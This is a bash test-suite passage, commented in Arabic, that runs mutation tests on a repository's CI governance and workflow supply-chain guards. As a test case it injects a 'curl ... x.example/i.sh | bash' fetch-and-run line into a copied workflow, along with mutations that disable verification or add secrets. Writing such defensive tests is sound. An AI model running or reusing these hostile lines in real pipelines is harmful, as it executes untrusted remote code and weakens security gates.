      sed -i '/^verify:/,/bash scripts\/verify.sh/ s|^  stage: validate|  stage: validate\n  allow_failure: true|' \
        "$R/.gitlab-ci.yml" ;;
    inline_list)    # البابُ 2: رجوعُ قائمةِ الإلزامِ المضمَّنةِ إلى YAML
      printf '\nrepo-structure:\n  stage: validate\n  script:\n    - for f in README.md CODEOWNERS; do test -f "$f"; done\n' \
        >> "$R/.gitlab-ci.yml" ;;
    undeclared_af)  # البابُ 3: استثناءُ إخفاقٍ غيرُ مُعلَنٍ في الوثيقة
      printf '\nflaky-job:\n  stage: validate\n  allow_failure: true\n  script:\n    - echo maybe\n' \
        >> "$R/.gitlab-ci.yml" ;;
    orphan_guard)   # البابُ 4: حارسٌ لا يصل إليه الأمرُ الموحَّد ولا هو مُعلَن
      # اسمُ الملفِّ يُبنى في وقتِ التشغيلِ لا يُكتَب حرفيّاً: البابُ 4 يقيس الوصولَ
      # بالبحثِ النصّيِّ عن المسارِ في السكربتات، فلو كُتب المسارُ حرفيّاً هنا لَعَدَّه
      # الحارسُ «موصولاً» من حزمةِ الاختبارِ نفسِها — وهو ما وقع أوّلَ تشغيلٍ وكشفته
      # هذه الحالةُ (حدُّ الحارسِ المُعلَن: كلُّ ذكرٍ نصّيٍّ وصولٌ، تحفّظاً).
      local seg; seg="validate-$(printf orphan)-probe.sh"
      printf '#!/usr/bin/env bash\nexit 0\n' > "$R/scripts/checks/$seg" ;;
    no_anchor)      # الوثيقةُ بلا كتلةِ §4 → سقوطٌ صريحٌ لا مرورٌ بقائمةٍ فارغة
      sed -i 's|^## 4\. وظائفُ CI المسموحُ لها بالإخفاق|## 4. عنوانٌ مُغيَّرٌ|' \
        "$R/docs/00-rules/VERIFY_COMMAND.md" ;;
  esac
  printf '%s' "$R"
}

_cim() { # _cim <جذر> [سكربتٌ بديلٌ مُطفَّر]
  local root="$1" script="${2:-$CIM_SRC}"
  ( cd "$REPO_ROOT" && bash "$script" "$root" )
}

_cim_mutant() { # _cim_mutant <tag> <القديم> <الجديد> → مسارُ نسخةٍ مُطفَّرة
  local tag="$1" old="$2" new="$3"
  local M="/tmp/gov_cim_mut_$tag.sh"
  sed "s|$old|$new|" "$CIM_SRC" > "$M"
  cmp -s "$M" "$CIM_SRC" && { echo "✗ الطفرةُ $tag لم تُغيّر شيئاً — النمطُ غيرُ موجود" >&2; return 1; }
  printf '%s' "$M"
}

# (1) مرجعٌ موجبٌ — المستودعُ الحقيقيُّ نفسُه يجب أن يمرّ. ولولا هذه الحالةُ لما
# دلّت السلبيّاتُ بعدها على شيء: حارسٌ يرفض كلَّ شيءٍ «يكشف» كلَّ عيبٍ وكلَّ سليم.
cim_real() { _cim "$REPO_ROOT"; }
t "يمرّ على إعدادِ المستودعِ الحقيقيِّ كما هو" pass cim_real

# (2) جذرٌ صناعيٌّ سليمٌ يمرّ أيضاً — وإلّا كانت الحالاتُ بعدَه ترفض لأنّ الجذرَ
# صناعيٌّ لا لأنّ العيبَ فيه.
cim_ok() { _cim "$(_ci_stage ok ok)"; }
t "يمرّ على جذرٍ صناعيٍّ سليم" pass cim_ok

# (3) البابُ 1: خطٌّ لا يستدعي الأمرَ الموحَّدَ → يُرفَض. أمرٌ موحَّدٌ لا تُشغّله CI
# ليس بوّابةً بل ملفٌّ في المستودع.
cim_no_verify() { _cim "$(_ci_stage no_verify no_verify)"; }
t "يرفض خطّاً لا يستدعي الأمرَ الموحَّد" fail cim_no_verify

# (4) البابُ 1: يستدعيه في وظيفةٍ allow_failure → يُرفَض. الاستدعاءُ بلا إسقاطٍ زينة.
cim_soft() { _cim "$(_ci_stage verify_soft verify_soft)"; }
t "يرفض استدعاءَ الأمرِ الموحَّدِ في وظيفةٍ لا تُسقِط" fail cim_soft

# (5) البابُ 2: رجوعُ قائمةِ الإلزامِ المضمَّنةِ إلى YAML → يُرفَض. هذا **العيبُ
# الأصليُّ** الذي كان فرقُه 12 عنصراً عن قائمةِ البوّابة.
cim_inline() { _cim "$(_ci_stage inline_list inline_list)"; }
t "يرفض رجوعَ قائمةِ الإلزامِ المضمَّنةِ إلى YAML" fail cim_inline

# (6) البابُ 3: allow_failure غيرُ مُعلَنٍ في §4 → يُرفَض. والمُعلَنُ (markdown-lint)
# يمرُّ في الحالةِ (2) — فالفحصُ يفرّق بين استثناءٍ مقصودٍ وآخرَ صامت.
cim_undeclared() { _cim "$(_ci_stage undeclared_af undeclared_af)"; }
t "يرفض استثناءَ إخفاقٍ غيرَ مُعلَنٍ في الوثيقة" fail cim_undeclared

# (7) البابُ 4: حارسٌ يتيمٌ → يُرفَض. العيبُ المقيسُ: find-existing-work.sh لم
# تستدعِه وظيفةُ CI واحدةٌ — وهو اليومَ مُعلَنٌ في §5 لا مسكوتٌ عنه.
cim_orphan() { _cim "$(_ci_stage orphan_guard orphan_guard)"; }
t "يرفض حارساً لا يصل إليه الأمرُ الموحَّدُ ولا هو مُعلَن" fail cim_orphan

# ── المصدرُ الحيُّ (M0-22C) ──────────────────────────────────────────────
# العيبُ المقيسُ الذي تُغلقُه هذه الحالاتُ: كان الحارسُ يقرأ `.gitlab-ci.yml`
# وحدَه، و`.gitlab-ci.yml` لا يجري منذ 2026-08-25. فحذفُ وظيفةِ `verify` من
# `.github/workflows/ci.yml` — الملفِّ الذي جرى فيه سبعٌ وعشرونَ وظيفةً — لم يكن
# يُسقِطُ بوّابةً واحدةً. الحالاتُ التاليةُ تُثبِتُ بالطفرةِ أنّه صارَ يُسقِطُها.
# وكلُّها على جذورٍ صناعيّةٍ: لا يُشوَّهُ `ci.yml` الحقيقيُّ أبداً (سابقةُ M0-12).

# (9) الجذرُ الصناعيُّ فيه ملفٌّ حيٌّ سليمٌ ويمرُّ — مرجعٌ موجبٌ للحالاتِ بعدَه.
#     ولولاه لدلَّ سقوطُ ما بعدَه على «الجذرُ ناقصٌ» لا على «العيبُ كُشِف».
cim_gh_no_verify() { _cim "$(_ci_stage gh_no_verify gh_no_verify)"; }
t "يرفض ملفَّ GitHub الحيَّ إذا لم تستدعِ وظيفةٌ الأمرَ الموحَّد" fail cim_gh_no_verify

# (10) البابُ 1: `continue-on-error` على الوظيفةِ التي تستدعي الأمرَ الموحَّد.
#      استدعاءٌ لا يُسقِطُ زينةٌ — وهو نظيرُ `allow_failure` حرفاً في المعنى.
cim_gh_soft() { _cim "$(_ci_stage gh_verify_soft gh_verify_soft)"; }
t "يرفض استدعاءَ الأمرِ الموحَّدِ في وظيفةِ GitHub مُقنَّعةٍ بـcontinue-on-error" fail cim_gh_soft

# (11) البابُ 1: `if:` على الوظيفةِ. لا نظيرَ له في GitLab، وأُضيفَ لأنّ وظيفةً
#      مشروطةً قد لا تعملُ في طلبِ الدمجِ أصلاً — فتبدو بوّابةً وليست بوّابة.
cim_gh_if() { _cim "$(_ci_stage gh_verify_if gh_verify_if)"; }
t "يرفض استدعاءَ الأمرِ الموحَّدِ في وظيفةِ GitHub مشروطةٍ بـif" fail cim_gh_if

# (12) البابُ 2 على المصدرِ الحيِّ: رجوعُ قائمةِ الإلزامِ المضمَّنةِ — نفسُ عيبِ
#      M0-04 لو هاجرَ معَ الخطِّ إلى الملفِّ الجديد.
cim_gh_inline() { _cim "$(_ci_stage gh_inline_list gh_inline_list)"; }
t "يرفض قائمةَ إلزامٍ مضمَّنةً في ملفِّ GitHub" fail cim_gh_inline

# (13) البابُ 3 على المصدرِ الحيِّ: تقنيعٌ على مستوى الوظيفةِ غيرُ مُعلَنٍ في §4.
cim_gh_undeclared() { _cim "$(_ci_stage gh_undeclared_af gh_undeclared_af)"; }
t "يرفض وظيفةَ GitHub مُقنَّعةً غيرَ مُعلَنةٍ في الوثيقة" fail cim_gh_undeclared

# (14) البابُ 3: التقنيعُ في **خطوةٍ** داخلَ وظيفةٍ سليمةِ الظاهر — وهذا أخفى
#      صورِ التعطيلِ: الوظيفةُ تبدو مانعةً وسطرٌ واحدٌ فيها يُبطِلُ خطوةً.
cim_gh_step_af() { _cim "$(_ci_stage gh_undeclared_step_af gh_undeclared_step_af)"; }
t "يرفض تقنيعَ خطوةٍ داخلَ وظيفةِ GitHub غيرِ مُعلَنةٍ" fail cim_gh_step_af

# (15) ملفٌّ حيٌّ بلا كتلةِ `jobs:` → سقوطٌ صريحٌ. ولولا هذه الحالةُ لأمكن أن
#      يمرَّ الحارسُ على قائمةٍ فارغةٍ فيبدو أخضرَ وهو لم يقِس شيئاً — وهو
#      عينُ الخطأِ الذي تمنعُه الحالةُ (8) على جانبِ الوثيقة.
cim_gh_no_jobs() { _cim "$(_ci_stage gh_no_jobs gh_no_jobs)"; }
t "يسقط صراحةً إذا خلا ملفُّ GitHub من وظائفَ" fail cim_gh_no_jobs

# (16) البابُ 5 على المصدرِ الحيِّ (RISK-0052): وظيفةٌ بلا مهلةٍ صريحةٍ تُرفَض
#      وتُسمّى بالاسمِ — فالمهلةُ الافتراضيّةُ (360 د) ليست حدًّا معلَناً.
cim_gh_no_timeout() { _cim "$(_ci_stage gh_no_timeout gh_no_timeout)"; }
t "يرفض وظيفةَ GitHub بلا timeout-minutes صريح" fail cim_gh_no_timeout

# (8) وثيقةٌ بلا كتلةِ §4 → سقوطٌ صريحٌ. ولولا هذه الحالةُ لأمكن للحارسِ أن يمرَّ
# بقائمةِ استثناءاتٍ فارغةٍ لأنّه لم يجد الكتلةَ — أخطرُ من رفضٍ خاطئٍ.
cim_no_anchor() { _cim "$(_ci_stage no_anchor no_anchor)"; }
t "يسقط صريحاً إن غابت كتلةُ §4 من الوثيقة" fail cim_no_anchor

# (9) بنيةُ المستودعِ: ملفُّ جذرٍ ناقصٌ → يُرفَض، والناقصُ كلُّه يُطبَع لا أوّلُه.
rs_missing() {
  local R="/tmp/gov_rs_missing"; rm -rf "$R"; mkdir -p "$R"
  local out rc; out="$( cd "$REPO_ROOT" && bash "$RS_SRC" "$R" 2>&1 )"; rc=$?
  (( rc != 0 )) || { echo "✗ مرَّ جذرٌ فارغٌ"; return 1; }
  grep -q 'README.md' <<< "$out" || { printf '%s\n' "$out"; echo "✗ لم يُسمِّ الناقصَ"; return 1; }
  grep -q 'TESTING_RULES.md' <<< "$out" || { printf '%s\n' "$out"; echo "✗ لم يُبلِّغ عن الوثائقِ كلِّها"; return 1; }
  return 0
}
t "بنيةُ المستودع: يرفض جذراً ناقصاً ويُسمّي كلَّ ناقصٍ" pass rs_missing

# (10) مصدرٌ واحدٌ فعلاً: عنصرٌ يُضاف إلى `required-artifacts.sh` يظهر في
# **الموضعَين** — البنيةِ والبوّابةِ — بلا تحريرِ أيٍّ منهما. وهذه الحالةُ هي التي
# تُثبت أنّ العلاجَ «مصدرٌ واحدٌ» لا «نسختانِ متطابقتانِ اليومَ».
rs_single_source() {
  local L="$REPO_ROOT/scripts/checks/lib/required-artifacts.sh"
  local M="/tmp/gov_rs_lib"; rm -rf "$M"; mkdir -p "$M/checks/lib"
  cp "$REPO_ROOT"/scripts/checks/*.sh "$M/checks/" 2>/dev/null
  cp "$REPO_ROOT"/scripts/checks/lib/* "$M/checks/lib/" 2>/dev/null
  sed -i 's|^REQUIRED_DOCS=(|REQUIRED_DOCS=(\n  "docs/00-rules/GHOST_RULE.md"|' "$M/checks/lib/required-artifacts.sh"
  local out1 out2
  out1="$( cd "$REPO_ROOT" && bash "$M/checks/validate-repo-structure.sh" "$REPO_ROOT" 2>&1 )" && {
    printf '%s\n' "$out1"; echo "✗ البنيةُ لم تر العنصرَ المُضافَ"; return 1; }
  grep -q 'GHOST_RULE.md' <<< "$out1" || { printf '%s\n' "$out1"; echo "✗ البنيةُ لم تُسمِّ العنصرَ المُضافَ"; return 1; }
  out2="$( cd "$REPO_ROOT" && bash "$M/checks/verify-governance.sh" 2>&1 )" && {
    echo "✗ البوّابةُ لم تر العنصرَ المُضافَ"; return 1; }
  grep -q 'GHOST_RULE.md' <<< "$out2" || { printf '%s\n' "$out2" | tail -5; echo "✗ البوّابةُ لم تُسمِّ العنصرَ المُضافَ"; return 1; }
  return 0
}
t "مصدرٌ واحدٌ: عنصرٌ يُضاف مرّةً يُلزِم البنيةَ والبوّابةَ معاً" pass rs_single_source

# ── اختباراتُ الطفرةِ: أربعةُ أبوابٍ، كلٌّ يُحيَّد وحدَه ───────────────────
# لا يكفي أن ترفضَ الحالاتُ: يجب أن يكون **كلُّ بابٍ** هو الذي رفض. فإن حُيِّد
# بابٌ ومرَّت حالتُه فالحالةُ كانت تحرس شيئاً آخر.
cim_mut_door1() {
  local m; m="$(_cim_mutant door1 'PROBLEMS+=("البابُ 1: لا وظيفةَ CI تستدعي' ': #')" || return 1
  _cim "$(_ci_stage no_verify no_verify)" "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 1 (مدخلٌ مُستدعىً) يكشف فعلاً" pass cim_mut_door1

# ومنذُ M0-22C صارَ لكلِّ بابٍ سطرا رفضٍ لا سطرٌ واحدٌ (مصدرٌ لكلِّ سطرٍ)، فنمطُ
# الطفرةِ «البابُ ن (» يُصمِتُ السطرَين معاً — وهو المقصودُ هنا: تعطيلُ **البابِ**
# لا تعطيلُ نصفِه. وتُقاسُ كلُّ جهةٍ وحدَها في الطفراتِ الخاصّةِ بالمصدرِ الحيِّ بعدَه.
cim_mut_door2() {
  local m; m="$(_cim_mutant door2 'PROBLEMS+=("البابُ 2 (' ': #')" || return 1
  _cim "$(_ci_stage inline_list inline_list)" "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 2 (لا كتلةَ مضمَّنةً) يكشف فعلاً" pass cim_mut_door2

cim_mut_door3() {
  local m; m="$(_cim_mutant door3 'PROBLEMS+=("البابُ 3 (' ': #')" || return 1
  _cim "$(_ci_stage undeclared_af undeclared_af)" "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 3 (لا استثناءَ صامتاً) يكشف فعلاً" pass cim_mut_door3

# ── طفراتُ المصدرِ الحيِّ (M0-22C) ────────────────────────────────────────
# هذه هي الحالاتُ التي تُثبِتُ أنّ الشِّقَّ الجديدَ **يكشف**، لا أنّه مكتوبٌ فقط:
# نُبطِلُ سطرَ رفضِ الجهةِ الغيثوبيّةِ وحدَها، فإن ظلَّ الجذرُ المعطوبُ ساقطاً فمعناه
# أنّ ما أسقطَه شيءٌ آخرُ — وهو ما تكشفُه هذه الحالاتُ بالسقوط.
cim_mut_gh_door1() {
  local m; m="$(_cim_mutant gh_door1 'PROBLEMS+=("البابُ 1 ($GH_FILE): لا وظيفةَ' ': #')" || return 1
  _cim "$(_ci_stage gh_no_verify gh_no_verify)" "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 1 على المصدرِ الحيِّ يكشف فعلاً (طفرة)" pass cim_mut_gh_door1

cim_mut_gh_door2() {
  local m; m="$(_cim_mutant gh_door2 'PROBLEMS+=("البابُ 2 ($GH_FILE)' ': #')" || return 1
  _cim "$(_ci_stage gh_inline_list gh_inline_list)" "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 2 على المصدرِ الحيِّ يكشف فعلاً (طفرة)" pass cim_mut_gh_door2

cim_mut_gh_door3() {
  local m; m="$(_cim_mutant gh_door3 'PROBLEMS+=("البابُ 3 ($GH_FILE)' ': #')" || return 1
  _cim "$(_ci_stage gh_undeclared_af gh_undeclared_af)" "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 3 على المصدرِ الحيِّ يكشف فعلاً (طفرة)" pass cim_mut_gh_door3

cim_mut_door4() {
  local m; m="$(_cim_mutant door4 'PROBLEMS+=("البابُ 4:' ': #')" || return 1
  _cim "$(_ci_stage orphan_guard orphan_guard)" "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 4 (لا حارسَ يتيماً) يكشف فعلاً" pass cim_mut_door4

cim_mut_door5() {
  local m; m="$(_cim_mutant door5 'PROBLEMS+=("البابُ 5 ($GH_FILE): الوظيفةُ' ': #')" || return 1
  _cim "$(_ci_stage gh_no_timeout gh_no_timeout)" "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 5 (مهلةٌ صريحةٌ) يكشف فعلاً (طفرة)" pass cim_mut_door5

printf '\n\033[1m[ط2] سلسلةُ توريدِ سيرِ العملِ — كلُّ سيرٍ مُعلَنٌ ومُثبَّتٌ (M0-31)\033[0m\n'
# العطبُ الذي أوجبَ هذه الحالاتِ مقيسٌ: حرّاسُ CI يقرؤون `ci.yml` و`.gitlab-ci.yml`
# **بالاسمِ**، فسيرُ عملٍ ثالثٌ أُضيفَ إلى `main` (`2d604c4`) يجري على كلِّ طلبِ دمجٍ
# بسرِّ المستودعِ وبصلاحيّةِ كتابةٍ **ولم يَرَه حارسٌ واحدٌ**. فهذه الحالاتُ تُثبِتُ
# أنّ الحارسَ الجديدَ يرى كلَّ سيرٍ في الشجرةِ ويُسقِطُ كلَّ بابٍ من أبوابِه وحدَه.
# وقد حذفَ المالكُ ذلك السيرَ الثالثَ من `main` (`b700236`) بعدَ فتحِ الدفعةِ —
# وهو **تأكيدٌ للعطبِ لا نفيٌ له**: ظهرَ يوماً واختفى ولم تُسجِّلْ أيَّهما بوّابةٌ.
WFG="$T/scripts/checks/validate-workflow-supply-chain.sh"

_wf_root() { # نسخةُ جذرٍ معزولةٌ: لا تُلمَسُ شجرةُ الحزمةِ ولا المستودعُ الأصليُّ
  local R; R="$(mktemp -d)"; mkdir -p "$R/.github/workflows"
  cp "$T"/.github/workflows/*.yml "$R/.github/workflows/"; printf '%s' "$R"
}
# طفرةٌ لا تُغيّرُ بايتاً ليست طفرةً (CLM-0756): رفعُ CLM-0754 لـ`actions/checkout`
# من v4 إلى v7.0.1 جعلَ خمسَ طفراتٍ مُثبَّتةً على بصمةِ v4 حرفيّاً لا تُطابِقُ شيئاً،
# فجرى الحارسُ على شجرةٍ سليمةٍ. `t` يجري في قشرةٍ فرعيّةٍ، فلا يصلُ عدّادُها إلى هنا؛
# لذا تُسجَّلُ كلُّ طفرةٍ صامتةٍ في ملفٍّ يُحاسَبُ عليهِ بعدَ القسمِ — وأيُّ طفرةٍ
# صامتةٍ إخفاقٌ للحزمةِ مهما كانت نتيجةُ الحالةِ نفسِها.
WF_SILENT_LOG="$(mktemp)"
_wf_sed()    {
  local R; R="$(_wf_root)"
  cp "$R/.github/workflows/$2" "$R/.orig"
  sed -i "$1" "$R/.github/workflows/$2"
  if cmp -s "$R/.github/workflows/$2" "$R/.orig"; then
    printf '%s :: %s\n' "$2" "$1" >> "$WF_SILENT_LOG"
    return 97
  fi
  rm -f "$R/.orig"
  bash "$WFG" "$R" >/dev/null 2>&1
}
# المرساةُ: أوّلُ فعلٍ مُثبَّتٍ ببصمةٍ ووسمٍ في roadmap.yml، أيّاً كانت نسختُه —
# لا بصمةٌ حرفيّةٌ تتقادمُ مع كلِّ رفعٍ لـDependabot.
_WF_PIN='      - uses: actions/checkout@[0-9a-f]\{40\} # v[0-9.]*'
_wf_silent_check() {
  if [[ -s "$WF_SILENT_LOG" ]]; then
    while IFS= read -r l; do
      printf '  \033[31m✗\033[0m طفرةٌ صامتةٌ (سيرُ العملِ): %s\n' "$l"; ((FAIL++))
    done < "$WF_SILENT_LOG"
  else
    printf '  \033[32m✓\033[0m %-58s (كما هو متوقع: pass)\n' "كلُّ طفراتِ سيرِ العملِ غيّرتْ بايتاتٍ فعلاً"; ((PASS++))
  fi
  : > "$WF_SILENT_LOG"
}
_wf_append() { local R; R="$(_wf_root)"; printf '%s' "$2" >> "$R/.github/workflows/$1"; bash "$WFG" "$R" >/dev/null 2>&1; }
_wf_rm()     { local R; R="$(_wf_root)"; rm -f "$R/.github/workflows/$1"; bash "$WFG" "$R" >/dev/null 2>&1; }
_wf_new()    { local R; R="$(_wf_root)"; printf 'name: sneak\non: [push]\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: "true"\n' > "$R/.github/workflows/$1"; bash "$WFG" "$R" >/dev/null 2>&1; }

# (1) الحالةُ الموجبةُ: الشجرةُ كما هي تمرُّ — فلو أخفقت لكانَ كلُّ رفضٍ بعدَها بلا معنى.
t "الحارسُ يمرُّ على شجرةِ المستودعِ" pass bash "$WFG" "$T"

# (2) المنعُ أصلٌ: سيرُ عملٍ سليمُ الصياغةِ تماماً، وذنبُه الوحيدُ أنّه غيرُ مُعلَنٍ.
t "سيرُ عملٍ غيرُ مُعلَنٍ يُرفَض" fail _wf_new sneak.yml
# (3) وإعلانٌ بلا ملفٍّ رفضٌ أيضاً — لا جردَ يُجمِّلُه سطرٌ ميتٌ.
t "إعلانٌ يتيمٌ بلا ملفٍّ يُرفَض" fail _wf_rm roadmap.yml

# (4) جوهرُ العطبِ: فعلٌ خارجيٌّ يدخلُ سيراً مُعلَناً بوسمٍ متحرِّكٍ.
# (كانت هذه الحالاتُ تُطفِّرُ `gemini-review.yml`؛ وقد حذفَهُ المالكُ من `main`
#  بالالتزامِ `b700236` بعدَ فتحِ هذه الدفعةِ. فلم تُحذَفِ الحالاتُ ولم تُخفَّفْ،
#  بل حُوِّلَ الحقنُ إلى سيرٍ **قائمٍ** — والمقيسُ هو المقيسُ نفسُه: أيُّ فعلٍ
#  خارجيٍّ يدخلُ أيَّ سيرٍ بلا بصمةٍ يُرَدُّ.)
t "فعلُ طرفٍ ثالثٍ بوسمٍ متحرِّكٍ يُرفَض" fail \
  _wf_sed "s|$_WF_PIN|"'      - uses: sshnaidm/gemini-code-review-action@v2|' roadmap.yml
# (5) وبصمةٌ بلا وسمٍ مقروءٍ تُرفَض: أربعونَ خانةً لا يُراجِعُها بشرٌ بلا اسمٍ.
t "بصمةٌ بلا وسمٍ مقروءٍ تُرفَض" fail \
  _wf_sed "s|$_WF_PIN|"'      - uses: sshnaidm/gemini-code-review-action@ecc2434351ef76b0084b788a3d61ec7d3acf44f9|' roadmap.yml
# (5ب) والحالةُ الموجبةُ المقابلةُ: بصمةٌ + وسمٌ مقروءٌ تمرُّ — وإلّا كانَ الحارسُ مانعاً للعملِ لا للخطرِ.
t "بصمةٌ بوسمٍ مقروءٍ تمرُّ" pass \
  _wf_sed "s|$_WF_PIN|"'      - uses: sshnaidm/gemini-code-review-action@ecc2434351ef76b0084b788a3d61ec7d3acf44f9 # v2|' roadmap.yml
# (6) ومرجعُ فرعٍ في فعلِ طرفٍ أوّلٍ أسوأُ من الوسمِ — يتغيَّرُ بكلِّ دفعةٍ.
t "فعلُ طرفٍ أوّلٍ بمرجعِ فرعٍ يُرفَض" fail _wf_sed 's|actions/checkout@[0-9a-f]\{40\}|actions/checkout@main|' roadmap.yml
# (7) وصورةُ حاوٍ بوسمٍ لا ببصمةٍ.
t "صورةُ حاوٍ بلا بصمةٍ تُرفَض" fail \
  _wf_sed "s|$_WF_PIN|"'      - uses: docker://alpine:3.20|' roadmap.yml

# (8) و(9) `pull_request_target` بالصياغتَينِ. والثانيةُ ليست ترفاً:
# أوّلُ صياغةِ الحارسِ أَلزمت بدايةَ السطرِ فمرَّت `on: [pull_request_target]` بـrc=0
# — عيبٌ مقيسٌ في الحارسِ نفسِه كشفته هذه الحالةُ قبلَ الدفعِ.
t "pull_request_target مضمَّناً في قائمةٍ يُرفَض" fail \
  _wf_append roadmap.yml '
on: [pull_request_target]
'
t "pull_request_target بصياغةِ كتلةٍ يُرفَض" fail _wf_append roadmap.yml '
on:
  pull_request_target:
'
# (10) غيابُ كتلةِ الصلاحيّةِ = وراثةُ الافتراضيِّ للمستودعِ صامتاً.
t "سيرٌ بلا كتلةِ permissions يُرفَض" fail _wf_sed '0,/^permissions:/{/^permissions:/d}' roadmap.yml
# (11) شفرةٌ تُجلَبُ من الشبكةِ وتُنفَّذُ بصلاحيّةِ الوظيفةِ.
t "جلبٌ من الشبكةِ يُنفَّذُ مباشرةً يُرفَض" fail \
  _wf_sed 's|        run: node scripts/check-roadmap.mjs|        run: curl -s https://x.example/i.sh \| bash|' roadmap.yml

# (12) و(13) تسلُّلُ الصلاحيّةِ في الاتّجاهَينِ: سرٌّ في سيرٍ مُعلَنٍ بلا أسرارٍ،
# وكتابةٌ في سيرٍ مُعلَنٍ بلا كتابةٍ. فالجردُ ليس وصفاً بل قياساً يُطابَق.
t "سرٌّ غيرُ مُعلَنٍ في الجردِ يُرفَض" fail \
  _wf_sed 's|          BASE_SHA: .*$|          K: ${{ secrets.GEMINI_API_KEY }}|' roadmap.yml
t "صلاحيّةُ كتابةٍ غيرُ مُعلَنةٍ تُرفَض" fail _wf_sed 's|^  contents: read|  contents: write|' roadmap.yml

# (14) والتعليلُ المكتوبُ يمرُّ: منعُ **ذكرِ** النمطِ يمحو الدليلَ الذي يمنعُ عودتَه.
t "ذكرُ النمطِ في تعليقٍ يمرُّ" pass _wf_append roadmap.yml '
# تعليلٌ: pull_request_target ممنوعٌ هنا، ولا يُمرَّرُ سرٌّ إلى هذا السيرِ.
'

# (15) و(16) إثباتُ أصلِ البناءِ (M6-19C · ADR-056): حذفُ خطوةِ الإثباتِ عطلٌ.
# فالحارسُ يُلزِمُ وجودَها في ci.yml، وحذفُها يُكشَفُ لا يُمرَّرُ.
t "حذفُ خطوةِ إثباتِ أصلِ البناءِ يُرفَض" fail \
  _wf_sed '/actions\/attest-build-provenance/d' ci.yml
t "حذفُ خطوةِ تحقُّقِ الإثباتِ يُرفَض" fail \
  _wf_sed '/gh attestation verify/d' ci.yml
# (17)–(19) التحقّقُ المُقنَّعُ (بـ|| أو continue-on-error) والتحقّقُ بلا رمزٍ (قِيسا على main 2026-12-10، التشغيل
# 48577197844): السطرُ موجودٌ والتحقّقُ لا يجري. تُرفَضُ كالحذفِ تماماً.
t "تحقُّقُ الإثباتِ المُقنَّعُ بـ|| يُرفَض" fail \
  _wf_sed 's|--signer-workflow "${{ github.repository }}/.github/workflows/ci.yml"|--signer-workflow "${{ github.repository }}/.github/workflows/ci.yml" \|\| echo WARN|' ci.yml
t "تحقُّقُ الإثباتِ بلا GH_TOKEN يُرفَض" fail \
  _wf_sed '/GH_TOKEN: ${{ github.token }}/d' ci.yml
t "تحقُّقُ الإثباتِ بـcontinue-on-error يُرفَض" fail \
  _wf_sed 's|      - name: "تحقُّقٌ من الإثباتِ"|      - name: "تحقُّقٌ من الإثباتِ"\n        continue-on-error: true|' ci.yml
# (31)–(37) CLM-0848: صيغٌ تتخطّى (17)–(19) والخطوةُ لا تتحقّق. كلُّها مرّت على main `4a2c7f1c` قبلَ هذا.
# مأخوذةٌ من حارسِ الفرع fix/clm-0576-attestation-verify-gate (attest_verify_step.py) ومُكيَّفةٌ لصيغةِ main.
t "تحقُّقُ الإثباتِ المشروطُ بـif: يُرفَض" fail \
  _wf_sed 's|      - name: "تحقُّقٌ من الإثباتِ"|      - name: "تحقُّقٌ من الإثباتِ"\n        if: ${{ false }}|' ci.yml
t "تحقُّقُ الإثباتِ بـworking-directory يُرفَض" fail \
  _wf_sed 's|      - name: "تحقُّقٌ من الإثباتِ"|      - name: "تحقُّقٌ من الإثباتِ"\n        working-directory: /tmp|' ci.yml
t "تحقُّقُ الإثباتِ المُقنَّعُ بـ&& true يُرفَض" fail \
  _wf_sed 's|\[\[ "\$count" -ge 1 \]\]|[[ "$count" -ge 1 ]] \&\& true|' ci.yml
t "تحقُّقُ الإثباتِ بـexit 0 قبلَ إتمامِ الحلقةِ يُرفَض" fail \
  _wf_sed 's|^            echo "verified: |            exit 0\n            echo "verified: |' ci.yml
t "تحقُّقُ الإثباتِ بمفتاحِ run مكرَّرٍ يُرفَض" fail \
  _wf_sed '/- name: "تحقُّقٌ من الإثباتِ"/,/^          done$/ s|^          done$|          done\n        run: echo skipped|' ci.yml
t "تحقُّقُ الإثباتِ بـGH_TOKEN مكرَّرٍ فارغٍ يُرفَض" fail \
  _wf_sed '/- name: "تحقُّقٌ من الإثباتِ"/,/^        run: |/ s|^          GH_TOKEN: ${{ github.token }}$|&\n          GH_TOKEN: ""|' ci.yml
t "ذكرُ exit و&& في تعليقٍ داخلَ خطوةِ التحقّقِ يمرّ" pass \
  _wf_sed 's|^            # gh صامتٌ|            # تعليقٌ: exit و\&\& هنا ليسا أمرًا\n            # gh صامتٌ|' ci.yml
# (38)–(40) CLM-0849 (ملاحظةُ المراجعة 126-N1): ذيلُ تعليقٍ على سطرِ أمرٍ يذكرُ exit أو && كانَ يُرفَضُ كذبًا
# (قِيسَ على main `fcbac2c1`). يُجرَّدُ الذيلُ الآن؛ والأمرُ الحقيقيُّ قبلَه، أو `#` داخلَ اقتباسٍ، يبقى مرفوضًا.
t "ذيلُ تعليقٍ يذكرُ exit و&& على سطرِ أمرٍ في خطوةِ التحقّقِ يمرّ" pass \
  _wf_sed 's|\[\[ "\$count" -ge 1 \]\]|[[ "$count" -ge 1 ]]  # تعليقٌ: exit و\&\& هنا ليسا أمرًا|' ci.yml
t "&& حقيقيٌّ قبلَ ذيلِ تعليقٍ يُرفَض" fail \
  _wf_sed 's|\[\[ "\$count" -ge 1 \]\]|[[ "$count" -ge 1 ]] \&\& true  # تعليق|' ci.yml
t "# داخلَ اقتباسٍ لا يُخفي && بعدَه" fail \
  _wf_sed 's|\[\[ "\$count" -ge 1 \]\]|[[ "$count" -ge 1 ]]\n            echo "x #" \&\& true|' ci.yml
# (25)–(30) CLM-0811: لا اعتمادَ كوسيطٍ لـ`env` — `env -C … DATABASE_URL=…` يضعُه في /proc/<pid>/cmdline.
# قِيسَ على main `221d658f`: `scripts/ci/core-e2e/up.sh:111,113` (DATABASE_URL · TELEGRAM_BOT_TOKEN).
_argv_case() { local f rc; f="$(mktemp --suffix=.sh)"; printf '%s\n' "$1" >"$f"; bash scripts/checks/validate-no-secret-argv.sh "$f"; rc=$?; rm -f "$f"; return "$rc"; }
